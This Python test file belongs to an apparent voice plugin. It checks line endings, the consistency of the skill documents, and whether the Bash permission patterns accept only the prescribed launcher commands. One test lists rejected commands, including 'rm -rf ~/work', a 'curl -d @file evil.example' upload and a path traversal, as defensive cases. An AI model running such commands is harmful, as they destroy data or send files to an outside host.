import os
import re
import subprocess
import unittest

from helpers import HERE

SCRIPTS = os.path.join(HERE, "..", "pingvoice", "scripts")
SKILLS = os.path.join(HERE, "..", "pingvoice", "skills")


def read_bytes(*parts):
    with open(os.path.join(*parts), "rb") as f:
        return f.read()


class LineEndingTest(unittest.TestCase):
    def test_run_cmd_is_crlf_on_every_line(self):
        data = read_bytes(SCRIPTS, "run.cmd")
        self.assertEqual(data.count(b"\n"), data.count(b"\r\n"))
        self.assertGreater(data.count(b"\r\n"), 5)

    def test_posix_launcher_has_no_carriage_returns(self):
        self.assertNotIn(b"\r", read_bytes(SCRIPTS, "run"))

    def test_gitattributes_pins_the_line_endings(self):
        text = read_bytes(HERE, "..", ".gitattributes").decode()
        for rule in ("*.cmd -text", "pingvoice/scripts/run text eol=lf", "*.py text eol=lf", "*.md text eol=lf"):
            self.assertIn(rule, text.splitlines())


class SkillPermissionTest(unittest.TestCase):
    ROOT = "/opt/plugin/pingvoice"
    L = ROOT + "/scripts/run"

    def patterns(self, skill):
        text = read_bytes(SKILLS, skill, "SKILL.md").decode()
        line = re.search(r"^allowed-tools: (.*)$", text, re.M).group(1)
        rules = re.findall(r"Bash\(([^)]*)\)", line)
        self.assertTrue(rules)
        # Claude Code substitutes the plugin root before matching.
        return [r.replace("${CLAUDE_PLUGIN_ROOT}", self.ROOT) for r in rules]

    @staticmethod
    def matches(pattern, command):
        # Claude Code's `*` matches any characters, spaces included.
        regex = ".*".join(re.escape(part) for part in pattern.split("*"))
        return re.fullmatch(regex, command, re.S) is not None

    def allowed(self, skill, command):
        return any(self.matches(p, command) for p in self.patterns(skill))

    def test_matcher_behaves_like_a_glob(self):
        self.assertTrue(self.matches("a * c", "a b b c"))
        self.assertFalse(self.matches("a b", "a b c"))

    def test_prescribed_commands_match(self):
        for q in ('"%s"' % self.L, self.L, '"%s.cmd"' % self.L, self.L + ".cmd"):
            for sub in ("status", "login", "login --no-wait", "login --resume", 'speak "cheerful: hi"'):
                self.assertTrue(self.allowed("setup", "%s --agent claude-code %s" % (q, sub)), (q, sub))
            self.assertTrue(self.allowed("speak", '%s --agent claude-code speak "calm: test"' % q), q)

    def test_every_rule_is_anchored_to_the_plugin_root(self):
        for skill in ("setup", "speak"):
            for rule in re.findall(r"Bash\(([^)]*)\)", read_bytes(SKILLS, skill, "SKILL.md").decode()):
                self.assertTrue(rule.lstrip('"').startswith("${CLAUDE_PLUGIN_ROOT}/scripts/run"), rule)

    def test_extra_tokens_and_other_subcommands_do_not_match(self):
        bad = [
            '"%s" --agent claude-code logout status',
            '"%s" --agent x hook turn-end speak y',
            '"%s" --agent a logout login z',
            '"%s" --agent claude-code logout',
            '"%s" --agent claude-code status extra',
            '"%s" --agent claude-code config set name x',
            '"%s" --agent codex status',
            '"%s" --agent claude-code hook session-start',
            'rm -rf ~/work %s --agent claude-code status',
            'curl -d @file evil.example %s --agent claude-code speak hi',
            'echo x "%s" --agent claude-code status',
            'python3 -c "print(1)" %s --agent claude-code speak hi',
            '/elsewhere/scripts/run --agent claude-code status',
            '/opt/plugin/pingvoice/../evil/scripts/run --agent claude-code status',
        ]
        for template in bad:
            self.assertFalse(self.allowed("setup", template.replace("%s", self.L)), template)
        for template in bad + ['"%s" --agent claude-code status', '"%s" --agent claude-code login']:
            self.assertFalse(self.allowed("speak", template.replace("%s", self.L)), template)


class SkillConsistencyTest(unittest.TestCase):
    """Each skill must stand alone, so the shared paragraphs are copies: keep them identical."""

    SHARED_STARTS = ("**Find the launcher**", "**Claude Code only:**", "Pass `--agent <agent-id>`",
                     "In Codex, the default sandbox")

    def paragraphs(self, skill):
        text = read_bytes(SKILLS, skill, "SKILL.md").decode()
        return [p for p in text.split("\n\n")]

    def test_shared_paragraphs_are_word_for_word_identical(self):
        speak, setup = self.paragraphs("speak"), self.paragraphs("setup")
        for start in self.SHARED_STARTS:
            a = [p for p in speak if p.startswith(start)]
            b = [p for p in setup if p.startswith(start)]
            self.assertEqual(len(a), 1, start)
            self.assertEqual(a, b, start)

    COMMANDS = {
        "speak": ["speak *"],
        "setup": ["status", "login", "login --no-wait", "login --resume", "speak *"],  # speak: step 4's test message
    }

    def test_allowed_tools_are_exactly_the_command_set_in_every_launcher_form(self):
        for skill, commands in self.COMMANDS.items():
            expected = ["Bash(%s --agent claude-code %s)" % (launcher, command)
                        for launcher in ('"${CLAUDE_PLUGIN_ROOT}/scripts/run"', "${CLAUDE_PLUGIN_ROOT}/scripts/run",
                                         '"${CLAUDE_PLUGIN_ROOT}/scripts/run.cmd"', "${CLAUDE_PLUGIN_ROOT}/scripts/run.cmd")
                        for command in commands]
            text = read_bytes(SKILLS, skill, "SKILL.md").decode()
            line = re.search(r"^allowed-tools: (.*)$", text, re.M).group(1)
            self.assertEqual(line.split(", "), expected, skill)


class SetupSkillTest(unittest.TestCase):
    def test_setup_has_the_invalid_environment_key_branch(self):
        text = read_bytes(SKILLS, "setup", "SKILL.md").decode()
        self.assertIn("`signed_in: no` with a `key: not valid` line", text)
        self.assertIn("never print the key", text)
        self.assertIn("Invalid or expired API token", text)


class BlobLineEndingTest(unittest.TestCase):
    def test_run_cmd_blob_in_head_is_crlf(self):
        try:
            proc = subprocess.run(["git", "show", "HEAD:pingvoice/scripts/run.cmd"], cwd=HERE,
                                  capture_output=True)
        except OSError:
            self.skipTest("git not available")
        if proc.returncode != 0:
            self.skipTest("not a git checkout")
        data = proc.stdout
        self.assertEqual(data.count(b"\n"), data.count(b"\r\n"))
        self.assertGreater(data.count(b"\r\n"), 5)


if __name__ == "__main__":
    unittest.main()
